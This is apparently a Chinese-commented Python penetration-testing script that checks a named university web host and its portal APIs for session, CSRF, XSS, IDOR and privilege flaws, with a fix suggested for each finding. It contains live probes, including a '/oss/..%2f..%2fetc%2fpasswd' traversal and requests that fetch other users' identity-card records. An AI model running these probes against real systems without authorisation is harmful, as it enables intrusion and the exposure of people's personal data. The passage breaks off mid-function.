#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
40_auth_test.py  带会话的账号类漏洞全量探测（只读）
==================================================
凭据来源二选一：
  --vault-item NAME     从 vault.dat 解密取账号密码（交互输入主密码）
  --user / --password   临时直接给
  --cookie "a=b; c=d"   已有会话，跳过登录

覆盖 14 项：
  A1  登录页是否明文 HTTP          A2  登录表单是否带 CSRF token
  A3  Cookie 属性 HttpOnly/Secure/SameSite
  A4  会话固定（登录前后 session 是否更换）
  A5  用户名枚举（不存在用户 vs 存在用户的提示差异）
  A6  退出登录后旧 Cookie 是否失效
  A7  未认证直接访问受保护页       A8  并发会话（二次登录旧会话是否仍有效）
  A9  水平越权 IDOR（数字 id 替换）  A10 垂直越权（教师访问管理端）
  A11 反射型 XSS（参数原样回显）     A12 上传接口带会话可达
  A13 关键表单缺 CSRF token          A14 敏感页缺 no-store 缓存头

纪律：只读、不爆破、不改业务数据、qps 默认 1、超时熔断、证据留存。
用法：
  python 40_auth_test.py --vault-item fjou-teacher --target www.fjou.cn --login /hytg_login.jsp
  python 40_auth_test.py --cookie "JSESSIONID=xxx" --target www.fjou.cn --port 443
"""

import argparse
import html
import importlib.util
import json
import os
import re
import sys
import time
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
VERSION = "2.0"
LEVEL_CN = {"critical": "严重", "high": "高危", "medium": "中危", "low": "低危", "info": "信息"}

ADMIN_PATHS = ["/cms/h/", "/cms/h/index.jsp", "/admin/", "/admin/index.jsp",
               "/system/", "/system/user/", "/manager/", "/manage/", "/console/"]
# 学生账号额外探这些：教师端与教务管理端，判断是否只靠前端藏菜单
TEACHER_PATHS = ["/jw/teacher/", "/jw/teacher/index.jsp", "/jw/admin/", "/jw/admin/index.jsp",
                 "/jw/manage/", "/jw/score/input", "/jw/score/import", "/jw/student/export",
                 "/jw/course/approve"]
UPLOAD_HINTS = ["/system/resource/smalledit/upload.jsp", "/system/resource/code/upload.jsp",
                "/upload.jsp", "/fileupload.jsp"]
LOGIN_HINTS = ["password", "passwd", "pwd", "login", "登录"]
TOKEN_HINTS = ["token", "csrf", "nonce", "_token", "authenticity", "verifycode", "captcha"]
PRIVACY_HINTS = ["学号", "姓名", "身份证", "工号", "成绩", "手机号", "一卡通"]
PHONE_RE = re.compile(r"(?<!\d)(1[3-9]\d{9})(?!\d)")
DENY_HINTS = ["无权限", "无权访问", "没有权限", "access denied", "forbidden"]


def load_base():
    spec = importlib.util.spec_from_file_location("recon_base", os.path.join(HERE, "10_recon.py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


BASE = load_base()
Logger = BASE.Logger
try:
    from ui import UI
except Exception:
    UI = None


# ------------------------------------------------------------------ 会话
class Session(object):
    """带 Cookie 的最小 HTTP 客户端：登录、跟随跳转、保留 Set-Cookie 原始属性。"""

    def __init__(self, qps=1.0, timeout=12.0, proxy=None, force_ip=None, ui_log=None):
        self.qps = qps
        self.timeout = timeout
        self.proxy = proxy
        self.force_ip = force_ip
        self.cookies = {}
        self.cookie_flags = []
        self.last = 0.0
        self.stats = {"requests": 0, "errors": 0}
        self.log = ui_log or (lambda *a, **k: None)

    def _wait(self):
        gap = 1.0 / max(self.qps, 0.1)
        delta = time.time() - self.last
        if delta < gap:
            time.sleep(gap - delta)
        self.last = time.time()

    def cookie_header(self):
        return "; ".join("%s=%s" % (k, v) for k, v in self.cookies.items())

    def request(self, scheme, host, path, port=None, method="GET", headers=None,
                body=None, follow=True, depth=0):
        import http.client
        import socket
        import ssl
        self._wait()
        port = port or (443 if scheme == "https" else 80)
        conn_host = self.force_ip or host
        hdrs = {"Host": host, "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                "Accept": "*/*", "Accept-Encoding": "identity", "Connection": "close"}
        if self.cookies:
            hdrs["Cookie"] = self.cookie_header()
        for k, v in (headers or {}).items():
            hdrs[k] = v
        if body is not None:
            hdrs["Content-Length"] = str(len(body))
        raw = b""
        status, reason, hdr_list = 0, "", []
        try:
            if scheme == "https":
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                sock = socket.create_connection((conn_host, port), timeout=self.timeout)
                wrapped = ctx.wrap_socket(sock, server_hostname=host)
                conn = http.client.HTTPSConnection(host, port, timeout=self.timeout, context=ctx)
                conn.sock = wrapped
            else:
                conn = http.client.HTTPConnection(conn_host, port, timeout=self.timeout)
            conn.putrequest(method, path, skip_host=True, skip_accept_encoding=True)
            for k, v in hdrs.items():
                conn.putheader(k, v)
            conn.endheaders(body)
            resp = conn.getresponse()
            status, reason = resp.status, resp.reason
            raw = resp.read(300000)
            hdr_list = [(k.lower(), v) for k, v in resp.getheaders()]
            conn.close()
            self.stats["requests"] += 1
        except Exception as exc:
            self.stats["errors"] += 1
            self.log("  请求异常 %s%s -> %s" % (host, path, exc))
            return {"status": 0, "headers": {}, "body": b"", "text": "", "error": str(exc)}

        headers_map = {}
        for k, v in hdr_list:
            if k == "set-cookie":
                part = v.split(";")[0]
                if "=" in part:
                    n, _, val = part.partition("=")
                    self.cookies[n.strip()] = val.strip()
                low = v.lower()
                self.cookie_flags.append({"set_cookie": v, "httponly": "httponly" in low,
                                          "secure": "; secure" in low,
                                          "samesite": "samesite" in low})
            else:
                headers_map[k] = v
        try:
            enc = "utf-8"
            m = re.search(r"charset=([\w\-]+)", headers_map.get("content-type", ""), re.I)
            if m:
                enc = m.group(1)
            text = raw.decode(enc, "replace")
        except Exception:
            text = raw.decode("utf-8", "replace")
        result = {"status": status, "headers": headers_map, "body": raw, "text": text, "error": ""}
        if follow and status in (301, 302, 303, 307) and depth < 3:
            loc = headers_map.get("location", "")
            if loc:
                nxt = urllib.parse.urlparse(loc)
                if nxt.netloc and nxt.netloc.lower() != host.lower():
                    # CAS 登录成功会跳到 service 所在域，跨域不跟，避免把成功判成失败
                    headers_map["x-cross-redirect"] = loc
                    return result
                np = nxt.path or "/"
                if nxt.query:
                    np += "?" + nxt.query
                return self.request(scheme, host, np, port, "GET", headers, None, True, depth + 1)
        return result


# ------------------------------------------------------------------ 解析工具
def parse_form(text):
    """返回表单列表：[{action, method, inputs:[{name,type,value}], has_token}]"""
    forms = []
    for block in re.findall(r"<form\b.*?</form>", text, re.S | re.I):
        m = re.search(r"<form\b([^>]*)>", block, re.I)
        attrs = m.group(1) if m else ""
        action = (re.search(r'action\s*=\s*["\']?([^"\'\s>]+)', attrs, re.I) or [None, ""])[1]
        method = ((re.search(r'method\s*=\s*["\']?(\w+)', attrs, re.I) or [None, "get"])[1]).upper()
        inputs = []
        for tag in re.findall(r"<input\b[^>]*>", block, re.I):
            name = (re.search(r'name\s*=\s*["\']?([^"\'\s>]+)', tag, re.I) or [None, ""])[1]
            typ = ((re.search(r'type\s*=\s*["\']?(\w+)', tag, re.I) or [None, "text"])[1]).lower()
            val = (re.search(r'value\s*=\s*["\']([^"\']*)', tag, re.I) or [None, ""])[1]
            if name:
                inputs.append({"name": name, "type": typ, "value": html.unescape(val)})
        has_token = any(any(h in i["name"].lower() for h in TOKEN_HINTS) for i in inputs)
        forms.append({"action": html.unescape(action), "method": method,
                      "inputs": inputs, "has_token": has_token, "raw": block[:400]})
    return forms


def pick_cred_fields(form):
    user_f = pass_f = None
    for i in form["inputs"]:
        n = i["name"].lower()
        if i["type"] in ("hidden", "submit", "button"):
            continue
        if pass_f is None and any(k in n for k in ("pass", "pwd", "secret")):
            pass_f = i["name"]
        elif user_f is None and any(k in n for k in ("user", "name", "account", "login", "uid", "no")):
            user_f = i["name"]
    return user_f, pass_f


def looks_like_login(text):
    low = (text or "").lower()
    if "logout" in low or "退出" in (text or "") or "注销" in (text or ""):
        return False          # 有退出入口 = 已登录页面
    has_pwd = any(k in low for k in ("type=\"password\"", "type='password'", "name=\"password\"",
                                     "name='password'", "name=\"pwd\"", "name='pwd'"))
    has_form = "<form" in low
    has_word = any(k in low for k in ("登录", "login", "sign in"))
    return has_form and has_pwd and has_word


def id_links(text, limit=6):
    """提取带数字 id 的站内链接，用于 IDOR 比对。"""
    out = []
    seen = set()
    for href in re.findall(r'href\s*=\s*["\']([^"\']+)["\']', text, re.I):
        href = html.unescape(href)
        if href.startswith(("#", "javascript:", "mailto:")):
            continue
        q = urllib.parse.urlparse(href)
        if not q.query:
            continue
        params = urllib.parse.parse_qsl(q.query, keep_blank_values=True)
        for k, v in params:
            if v.isdigit() and len(v) <= 9 and (q.path, k) not in seen:
                seen.add((q.path, k))
                out.append({"path": q.path or "/", "param": k, "value": v})
                break
        if len(out) >= limit:
            break
    return out


class AuthTest(object):
    def __init__(self, args, log):
        self.args = args
        self.log = log
        self.ui = UI(color=False if args.no_color else None) if UI else None
        self.sess = Session(qps=args.qps, timeout=args.timeout, proxy=args.proxy,
                            force_ip=args.force_ip, ui_log=log.log)
        self.findings = []
        self.records = {"login": {}, "cookie": [], "session": {}, "idor": [],
                        "vertical": [], "xss": [], "upload": [], "csrf": [],
                        "unauth": [], "logout": {}, "enum": {}, "cache": []}
        self.scheme = "https" if args.port in (443, 8443) else "http"

    def add(self, level, title, target, evidence, confidence, verify, fix, module):
        self.findings.append({"level": level, "level_cn": LEVEL_CN.get(level, level),
                              "title": title, "target": target, "evidence": evidence,
                              "confidence": confidence, "verify": verify, "fix": fix,
                              "module": module})
        if self.ui is not None:
            self.ui.hit(level, title, target)
        self.log.log("  [%s] %s <- %s" % (LEVEL_CN.get(level, level), title, target))

    def get(self, path, **kw):
        return self.sess.request(self.scheme, self.args.target, path, self.args.port, **kw)

    # ---------- 登录 ----------
    def login(self):
        user = self.args.user
        secret = self.args.password
        if self.args.vault_item:
            try:
                from vault import Vault, ask_password
            except Exception as exc:
                self.log.log("  保险箱模块加载失败: %s" % exc)
                return False
            vault = Vault(self.args.vault)
            item = vault.get(ask_password(), self.args.vault_item)
            if not item:
                self.log.log("  保险箱里没有条目 %s" % self.args.vault_item)
                return False
            user, secret = item["username"], item["password"]
        if not user or not secret:
            self.log.log("  没有账号密码，跳过登录")
            return False

        page = self.get(self.args.login)
        if page["status"] == 0:
            self.log.log("  登录页不可达")
            return False
        before_cookie = dict(self.sess.cookies)
        forms = parse_form(page["text"])
        target_form = None
        for f in forms:
            u, p = pick_cred_fields(f)
            if u and p:
                target_form = f
                break
        if not target_form:
            self.log.log("  登录页未找到账号密码表单（可能是 JS 渲染）")
            self.records["login"] = {"ok": False, "reason": "no_form"}
            return False

        u_name, p_name = pick_cred_fields(target_form)
        pairs = []
        for i in target_form["inputs"]:
            if i["type"] in ("submit", "button", "checkbox", "radio"):
                continue
            if i["name"] == u_name:
                pairs.append((i["name"], user))
            elif i["name"] == p_name:
                pairs.append((i["name"], secret))
            else:
                pairs.append((i["name"], i["value"]))
        body = urllib.parse.urlencode(pairs).encode("utf-8")
        action = target_form["action"] or self.args.login
        if action.lower().startswith("http"):
            action = "/" + action.split("/", 3)[3]
        if not action.startswith("/"):
            action = "/" + action
        resp = self.get(action, method="POST", body=body,
                        headers={"Content-Type": "application/x-www-form-urlencoded",
                                 "Referer": "%s://%s%s" % (self.scheme, self.args.target, self.args.login)})
        cross = bool(resp["headers"].get("x-cross-redirect"))
        ok = (resp["status"] in (200, 302, 303) or cross) and not any(
            k in resp["text"] for k in ("密码错误", "用户名或密码", "登录失败", "invalid credentials"))
        if cross:
            self.records.setdefault("cross_redirect", []).append(resp["headers"]["x-cross-redirect"])
        after_cookie = dict(self.sess.cookies)
        fixed = bool(before_cookie) and all(after_cookie.get(k) == v for k, v in before_cookie.items())
        self.records["login"] = {"ok": ok, "status": resp["status"], "action": action,
                                 "user_field": u_name, "pass_field": p_name,
                                 "before_cookies": list(before_cookie.keys()),
                                 "after_cookies": list(after_cookie.keys()),
                                 "session_fixed": fixed}
        if ok and fixed and before_cookie:
            self.add("medium", "会话固定：登录前后 Session 未更换", self.args.target,
                     "登录前 %s，登录后 %s" % (list(before_cookie.keys()), list(after_cookie.keys())),
                     "verified", "登录前记录 cookie，登录成功后再看是否换发新 session",
                     "登录成功后强制重建会话并作废旧 session", "A4")
        self.log.log("  登录%s（状态 %s）" % ("成功" if ok else "失败", resp["status"]))
        return ok

    # ---------- 各项检查 ----------
    def check_cookie_flags(self):
        bad = [c for c in self.sess.cookie_flags if not (c["httponly"] and c["secure"] and c["samesite"])]
        self.records["cookie"] = self.sess.cookie_flags
        if not bad:
            return
        names = []
        for c in bad:
            raw = c["set_cookie"]
            names.append(raw.split(";")[0].split("=")[0])
        self.add("medium", "会话 Cookie 缺安全属性（HttpOnly/Secure/SameSite）", self.args.target,
                 "涉及 Cookie: %s；样例 %s" % (", ".join(names[:5]), bad[0]["set_cookie"][:80]),
                 "verified", "浏览器 F12 → Application → Cookies 核对三个属性",
                 "Set-Cookie 增加 HttpOnly; Secure; SameSite=Lax", "A3")

    def check_login_page(self):
        page = self.get(self.args.login)
        forms = parse_form(page["text"])
        plain = any(f["action"].lower().startswith("http://") for f in forms)
        if plain:
            self.add("high", "登录表单提交到明文 HTTP", self.args.login,
                     "表单 action 为 http://，账号密码明文传输", "verified",
                     "抓包确认登录请求是否明文", "全站强制 HTTPS 并加 HSTS", "A1")
        no_token = [f for f in forms if not f["has_token"]]
        self.records["csrf"] = [{"action": f["action"], "has_token": f["has_token"],
                                 "inputs": [i["name"] for i in f["inputs"]]} for f in forms]
        if forms and no_token:
            self.add("medium", "登录表单缺 CSRF token", self.args.login,
                     "%d 个表单中 %d 个无 token 字段" % (len(forms), len(no_token)), "verified",
                     "构造跨站表单自动提交，观察是否被接受（需窗口）",
                     "表单加一次性 token 并校验 Referer/Origin", "A2")

    def check_username_enum(self):
        if not self.args.login or not self.args.user:
            return
        page = self.get(self.args.login)
        forms = parse_form(page["text"])
        target_form = None
        for f in forms:
            u, p = pick_cred_fields(f)
            if u and p:
                target_form = f
                break
        if not target_form:
            return
        u_name, p_name = pick_cred_fields(target_form)
        action = target_form["action"] or self.args.login
        if action.lower().startswith("http"):
            action = "/" + action.split("/", 3)[3]
        if not action.startswith("/"):
            action = "/" + action

        def try_login(user_val, pass_val):
            pairs = [(i["name"], i["value"]) for i in target_form["inputs"]
                     if i["type"] not in ("submit", "button", "checkbox", "radio")]
            pairs = [(n, user_val if n == u_name else (pass_val if n == p_name else v))
                     for n, v in pairs]
            return self.get(action, method="POST",
                            body=urllib.parse.urlencode(pairs).encode("utf-8"),
                            headers={"Content-Type": "application/x-www-form-urlencoded"})

        real = try_login(self.args.user, "Kaida!Wrong#2026")
        fake = try_login("kaida_no_such_user_%d" % int(time.time()), "Kaida!Wrong#2026")
        tail_real = (real["text"] or "")[-400:]
        tail_fake = (fake["text"] or "")[-400:]
        self.records["enum"] = {"real_status": real["status"], "fake_status": fake["status"],
                                "real_len": len(real["text"]), "fake_len": len(fake["text"]),
                                "diff": tail_real != tail_fake}
        text_diff = tail_real.strip() != tail_fake.strip()
        if real["status"] != fake["status"] or text_diff or abs(len(tail_real) - len(tail_fake)) > 20:
            self.add("medium", "登录响应存在差异，可用于用户名枚举", self.args.login,
                     "存在用户 %d/%d 字节，不存在用户 %d/%d 字节" % (
                         real["status"], len(real["text"]), fake["status"], len(fake["text"])),
                     "inferred", "用两个已知存在与不存在的账号各试一次，比对提示文案",
                     "统一错误提示为「账号或密码错误」，不区分存在性", "A5")

    def check_unauth(self):
        probe = self.args.protected or "/"
        anon = Session(qps=self.args.qps, timeout=self.args.timeout, force_ip=self.args.force_ip)
        resp = anon.request(self.scheme, self.args.target, probe, self.args.port)
        ok = resp["status"] in (200, 206) and not looks_like_login(resp["text"])
        self.records["unauth"] = [{"path": probe, "status": resp["status"],
                                   "len": len(resp["text"]), "exposed": ok}]
        if ok and probe != "/":
            self.add("high", "未认证可直接访问受保护页面", "%s%s" % (self.args.target, probe),
                     "清空 Cookie 后仍返回 %d，长度 %d" % (resp["status"], len(resp["text"])),
                     "verified", "浏览器无痕模式打开同一 URL，确认无需登录",
                     "服务端补会话校验；静态化页面移入受控目录", "A7")

    def check_logout(self):
        before = dict(self.sess.cookies)
        link = None
        page = self.get(self.args.protected or "/")
        for m in re.findall(r'href\s*=\s*["\']([^"\']*(?:logout|exit|signout)[^"\']*)["\']',
                            page["text"], re.I):
            link = html.unescape(m)
            break
        if not link:
            return
        if link.lower().startswith("http"):
            link = "/" + link.split("/", 3)[3]
        if not link.startswith("/"):
            link = "/" + link
        self.get(link)
        saved = dict(self.sess.cookies)
        self.sess.cookies = dict(before)
        after = self.get(self.args.protected or "/")
        still = after["status"] in (200, 206) and not looks_like_login(after["text"])
        self.sess.cookies = saved
        self.records["logout"] = {"link": link, "still_valid": still}
        if still:
            self.add("medium", "退出登录后旧 Cookie 仍然有效", "%s%s" % (self.args.target, link),
                     "退出后复用退出前的 Cookie 仍返回 %d" % after["status"], "verified",
                     "退出后保存旧 Cookie 再请求受保护页，比较状态码",
                     "退出时服务端销毁会话；缩短会话有效期", "A6")

    def check_idor(self):
        page = self.get(self.args.protected or "/")
        links = id_links(page["text"])
        if not links:
            self.log.log("  页面没找到带数字 id 的链接，跳过 IDOR")
            return
        for item in links:
            if self.ui is not None:
                self.ui.note("IDOR 试用 %s?%s=%s" % (item["path"], item["param"], item["value"]))
            base = self.get("%s?%s=%s" % (item["path"], item["param"], item["value"]))
            nxt_val = str(int(item["value"]) + 1)
            nxt = self.get("%s?%s=%s" % (item["path"], item["param"], nxt_val))
            denied = any(h in (nxt["text"] or "") for h in DENY_HINTS)
            content_diff = (nxt["text"] or "") != (base["text"] or "")
            changed = (nxt["status"] != base["status"] or content_diff
                       or abs(len(nxt["text"]) - len(base["text"])) > max(40, len(base["text"]) * 0.03))
            private = any(h in (nxt["text"] or "") for h in PRIVACY_HINTS)
            self.records["idor"].append({"path": item["path"], "param": item["param"],
                                         "from": item["value"], "to": nxt_val,
                                         "base_status": base["status"], "next_status": nxt["status"],
                                         "base_len": len(base["text"]), "next_len": len(nxt["text"]),
                                         "changed": changed, "denied": denied, "private": private})
            if changed and private and not denied:
                self.add("medium", "疑似水平越权（IDOR）：%s 参数 %s" % (item["path"], item["param"]),
                         "%s:%d%s" % (self.args.target, self.args.port, item["path"]),
                         "id=%s → %d/%d 字节；id=%s → %d/%d 字节；响应含个人信息特征" % (
                             item["value"], base["status"], len(base["text"]),
                             nxt_val, nxt["status"], len(nxt["text"])),
                         "inferred",
                         "用第二个账号的会话交叉确认：A 的 id 能否读到 B 的数据；"
                         "确认后用 GET 留证，不改任何数据",
                         "服务端按会话主体校验资源归属；用不可枚举的随机 ID", "A9")

    def check_vertical(self):
        paths = ADMIN_PATHS[:]
        if self.args.role == "student":
            paths = TEACHER_PATHS + paths
        for path in paths[:self.args.max_admin]:
            resp = self.get(path)
            exposed = resp["status"] in (200, 206) and not looks_like_login(resp["text"])
            self.records["vertical"].append({"path": path, "status": resp["status"],
                                             "len": len(resp["text"]), "exposed": exposed})
            if exposed:
                self.add("medium", "教师会话可访问管理端路径（垂直越权待确认）",
                         "%s%s" % (self.args.target, path),
                         "HTTP %d，长度 %d，响应非登录页" % (resp["status"], len(resp["text"])),
                         "inferred", "确认该页是否为管理功能；尝试只读列表接口验证数据范围",
                         "按角色鉴权；管理端独立域名并加二次认证", "A10")

    def check_xss(self):
        marker = "kaida%dxss" % int(time.time())
        payload = "<%s>" % marker
        base = self.args.xss_path or self.args.protected or "/"
        path = "%s?%s=%s" % (base, self.args.xss_param,
                             urllib.parse.quote(payload))
        resp = self.get(path)
        reflected = marker in (resp["text"] or "") and payload in (resp["text"] or "")
        self.records["xss"] = [{"path": path, "status": resp["status"], "reflected": reflected}]
        if reflected:
            self.add("medium", "参数原样回显，存在反射型 XSS 风险", "%s%s" % (self.args.target, path),
                     "响应中原样出现 %s（未编码）" % payload, "inferred",
                     "用 <script>alert(1)</script> 在浏览器验证（需窗口），确认执行域与影响面",
                     "输出编码；CSP 限制内联脚本", "A11")

    def check_upload(self):
        for path in UPLOAD_HINTS:
            resp = self.get(path)
            if resp["status"] in (200, 405, 500):
                self.records["upload"].append({"path": path, "status": resp["status"],
                                               "len": len(resp["text"])})
                self.add("medium", "上传接口在登录态下可达: %s" % path,
                         "%s%s" % (self.args.target, path),
                         "HTTP %d，长度 %d" % (resp["status"], len(resp["text"])), "inferred",
                         "只用空 multipart 试探；真文件与后缀绕过留到授权窗口",
                         "上传接口校验角色与后缀白名单", "A12")

    def check_forms_token(self):
        page = self.get(self.args.protected or "/")
        forms = parse_form(page["text"])
        risky = []
        for f in forms:
            names = " ".join(i["name"].lower() for i in f["inputs"])
            if any(k in names for k in ("password", "pwd", "email", "phone", "role", "admin")):
                if not f["has_token"]:
                    risky.append(f)
        if risky:
            self.records["csrf"].append({"risky_forms": len(risky),
                                         "actions": [f["action"] for f in risky[:5]]})
            self.add("medium", "敏感表单缺 CSRF token（%d 个）" % len(risky),
                     self.args.protected or "/",
                     "涉及表单: %s" % ", ".join((f["action"] or "-") for f in risky[:5]),
                     "verified", "核对提交接口是否另校验 Referer/Origin",
                     "表单加一次性 token；服务端校验 Origin", "A13")

    def check_cache_headers(self):
        page = self.get(self.args.protected or "/")
        cc = (page["headers"].get("cache-control") or "").lower()
        self.records["cache"].append({"path": self.args.protected or "/", "cache_control": cc})
        if page["status"] in (200, 206) and "no-store" not in cc and "private" not in cc:
            self.add("low", "敏感页缺 no-store 缓存控制", self.args.protected or "/",
                     "Cache-Control: %s" % (cc or "未设置"), "verified",
                     "浏览器后退或共享代理缓存是否可见个人信息",
                     "敏感页返回 Cache-Control: no-store, private", "A14")

    def check_id_enum(self):
        """学号/工号可枚举：只用自己编号 ±1 各取一条，证明可遍历，不做批量爬取。"""
        if not (self.args.student_id and self.args.idor_path):
            self.log.log("  未提供 --student-id 与 --idor-path，跳过枚举检查")
            return
        sid = self.args.student_id.strip()
        if not sid.isdigit():
            self.log.log("  编号不是纯数字，跳过枚举检查：%s" % sid)
            return
        hits = []
        for delta in (-1, 1):
            nid = str(int(sid) + delta)
            path = self.args.idor_path.replace("{id}", nid)
            resp = self.get(path)
            private = [h for h in PRIVACY_HINTS if h in (resp["text"] or "")]
            ok = resp["status"] in (200, 206) and bool(private)
            hits.append({"id": nid, "path": path, "status": resp["status"],
                         "len": len(resp["text"]), "private": private, "hit": ok})
            if self.ui is not None:
                self.ui.note("枚举 %s -> %d/%d 字节" % (nid, resp["status"], len(resp["text"])))
        self.records["id_enum"] = {"self_id": sid, "probes": hits}
        if any(h["hit"] for h in hits):
            self.add("medium", "编号可枚举：换相邻编号仍返回他人信息", self.args.idor_path,
                     "自己 %s；%s" % (sid, "; ".join(
                         "%s→%d 含%s" % (h["id"], h["status"], ",".join(h["private"][:2]))
                         for h in hits if h["hit"])),
                     "inferred",
                     "只取 ±1 两条即可证明可遍历；报告里注明未做批量抓取，避免影响他人数据",
                     "用随机不可猜 ID 或服务端按主体校验；接口加频率限制", "A15")

    def check_pii(self):
        """响应里是否出现完整身份证号、手机号等超量字段（前端不展示但接口已返回）。"""
        page = self.get(self.args.protected or "/")
        text = page["text"] or ""
        ids = re.findall(r"\b\d{17}[\dXx]\b", text)
        phones = PHONE_RE.findall(text)
        addr = re.findall(r"(?:住址|地址|家庭住址)\s*[:：]\s*([^<\s]{4,40})", text)
        self.records["pii"] = {"path": self.args.protected or "/", "id_cards": ids[:3],
                               "phones": phones[:3], "addr": addr[:2], "len": len(text)}
        if ids:
            self.add("medium", "接口返回完整身份证号", self.args.protected or "/",
                     "命中 %d 个身份证号（样例已截断：%s...），页面通常不渲染该字段" % (
                         len(ids), ids[0][:6]),
                     "verified",
                     "确认该字段是否为当前登录人本人；若是他人则升级为越权泄露",
                     "接口按需返回字段；身份证号脱敏展示", "A16")
        if addr:
            self.add("low", "接口返回住址等非必要个人信息", self.args.protected or "/",
                     "命中字段样例: %s" % addr[0][:20], "verified",
                     "核对页面是否展示；未展示即为超量返回",
                     "最小化返回字段", "A16")

    # ---------- 门户 API 专项（v2.0：金智 CASP/Gemini 平台） ----------
    def check_portal_api(self):
        """对门户宿主（i.* 类金智一网通办）做 API 级 PII / IDOR / OSS / SSO 检查。"""
        host = self.args.portal_host
        if not host:
            return
        rec = {"host": host}
        # 1) getLoginUser：用户档案接口
        r = self.sess.request(self.scheme, host, "/getLoginUser", self.args.port)
        import re as _re
        text = r["text"] or ""
        m_id = _re.search(r'"userAlias"\s*:\s*"(\d{17}[\dXx])"', text)
        m_phone = _re.search(r'"phone"\s*:\s*"(\d{11})"', text)
        m_acc = _re.search(r'"userAccount"\s*:\s*"([^"]+)"', text)
        own_acc = m_acc.group(1) if m_acc else ""
        rec["profile"] = {"status": r["status"], "has_idcard": bool(m_id),
                          "idcard": (m_id.group(1)[:6] + "***") if m_id else None,
                          "has_phone": bool(m_phone), "account": own_acc}
        if r["status"] == 200 and m_id:
            self.add("medium", "门户用户档案接口返回完整身份证号（未脱敏）",
                     "%s/getLoginUser" % host,
                     "响应含 userAlias=完整 18 位身份证号（样例前缀 %s***）；"
                     "若该接口存在越权则升级为高危" % (m_id.group(1)[:6]),
                     "verified", "浏览器登录门户后 F12 查看 /getLoginUser 响应",
                     "接口按需返回字段；身份证号一律脱敏（前 6 后 4）", "P1")
        # 2) getLoginUser IDOR：换参数取他人档案（只读，参数注入式）
        idor_variants = []
        for k in ("wid", "personWid", "userAccount", "uid", "userId", "xh", "userWid", "account"):
            nid = str(int(own_acc) + 1) if (own_acc and own_acc.isdigit()) else "99999999999"
            path = "/getLoginUser?%s=%s" % (k, nid)
            rr = self.sess.request(self.scheme, host, path, self.args.port)
            other = _re.search(r'"userName"\s*:\s*"([^"]+)"', rr["text"] or "")
            own_name = _re.search(r'"userName"\s*:\s*"([^"]+)"', text)
            changed = bool(other) and other.group(1) != (own_name.group(1) if own_name else None)
            idor_variants.append({"param": k, "status": rr["status"], "changed": changed})
            if changed:
                self.add("critical", "门户档案接口 IDOR：可读取他人用户档案（含身份证）",
                         "%s/getLoginUser?%s=%s" % (host, k, nid),
                         "参数 %s 改变后返回他人姓名与完整身份证号" % k, "verified",
                         "换 2-3 个参数名复测；证据中他人信息全部脱敏",
                         "服务端只信任会话主体，忽略客户端身份参数", "P2")
        rec["profile_idor"] = idor_variants
        # 3) Gemini grid IDOR（需 --gemini-app 指定应用名）
        if self.args.gemini_app:
            app = self.args.gemini_app
            base = self.sess.request(self.scheme, host,
                                     "/gemini/sys/%s/queryGridData.do" % app, self.args.port,
                                     method="POST",
                                     body=("alias=%s&pageSize=10&pageNumber=1" % self.args.grid_alias).encode())
            for k in ("xh", "userId", "studentId", "applier", "ownerId", "flowUserId"):
                rr = self.sess.request(self.scheme, host,
                                       "/gemini/sys/%s/queryGridData.do" % app, self.args.port,
                                       method="POST",
                                       body=("alias=%s&pageSize=10&pageNumber=1&%s=%s" % (
                                           self.args.grid_alias, k,
                                           str(int(self.args.student_id) + 1)
                                           if (self.args.student_id and self.args.student_id.isdigit())
                                           else "99999999999")).encode())
                changed = (rr["text"] or "") != (base["text"] or "")
                rec.setdefault("grid_idor", []).append({"param": k, "changed": changed})
                if changed:
                    self.add("high", "Gemini 流程网格 IDOR：可查询他人流程数据",
                             "%s/gemini/sys/%s/queryGridData.do" % (host, app),
                             "参数 %s 改变后响应内容变化（疑似返回他人数据）" % k,
                             "inferred", "浏览器对照两个学号的返回内容确认归属",
                             "grid 查询强制绑定会话用户", "P3")
        # 4) OSS 签名机制
        r_oss = self.sess.request(self.scheme, host, "/oss/..%%2f..%%2fetc%%2fpasswd", self.args.port)
        r_oss2 = self.sess.request(self.scheme, host, "/oss/iconLab/", self.args.port)
        rec["oss"] = {"traversal_status": r_oss["status"], "traversal_error": r_oss.get("error", ""),
                      "dir_status": r_oss2["status"], "dir_error": r_oss2.get("error", "")}
        if r_oss["status"] in (200, 206) and "root" in (r_oss["text"] or "").lower():
            self.add("high", "OSS 路径穿越可读取服务器文件", "%s/oss/" % host,
                     "编码穿越返回文件内容", "verified", "复核返回内容", "OSS 前缀隔离与穿越过滤", "P4")
        # 5) CAS service http 回跳（票据明文面）
        if self.args.cas_host:
            enc = urllib.parse.quote("http://%s/" % host, safe="")
            rc = self.sess.request("https", self.args.cas_host,
                                   "/authserver/login?type=userNameLogin&service=" + enc, 443)
            accepted = "passwordText" in (rc["text"] or "")
            rec["cas_http_service"] = {"accepted": accepted}
            if accepted:
                self.add("high", "CAS 注册了 http:// 回跳：%s 的 SSO 票据将经明文传输" % host,
                         "%s (service=http://%s/)" % (self.args.cas_host, host),
                         "service=http://%s/ 被 CAS 接受（登录表单正常渲染）；"
                         "票据在 http 段 302 Location 中回显可被同网段截获" % host,
                         "verified", "登录一次，在同网段抓 http 段 302 的 Location 头",
                         "CAS 应用注册表删除 http:// 条目，仅保留 https", "P5")
        self.records["portal_api"] = rec

    # ---------- 运行 ----------
    def run(self):
        if self.ui is not None:
            self.ui.header("账号类漏洞探测 v%s" % VERSION,
                           "目标 %s:%d" % (self.args.target, self.args.port), "只读 · qps %.1f" % self.args.qps)
        if self.args.cookie:
            for part in self.args.cookie.split(";"):
                if "=" in part:
                    k, _, v = part.strip().partition("=")
                    self.sess.cookies[k] = v
            self.records["login"] = {"ok": True, "by": "cookie"}
            if self.ui is not None:
                self.ui.ok("使用已有 Cookie，共 %d 个" % len(self.sess.cookies))
        else:
            ok = self.login()
            if not ok and not self.args.allow_anon:
                self.log.log("  登录失败，只做匿名项")
                if self.ui is not None:
                    self.ui.warn("登录未成功，仅执行匿名项（A1/A2 与未认证重放）")

        tasks = [("A3", "Cookie 属性", self.check_cookie_flags),
                 ("A1/A2", "登录页与表单", self.check_login_page),
                 ("A5", "用户名枚举", self.check_username_enum),
                 ("A7", "未认证重放", self.check_unauth)]
        if self.args.portal_host:
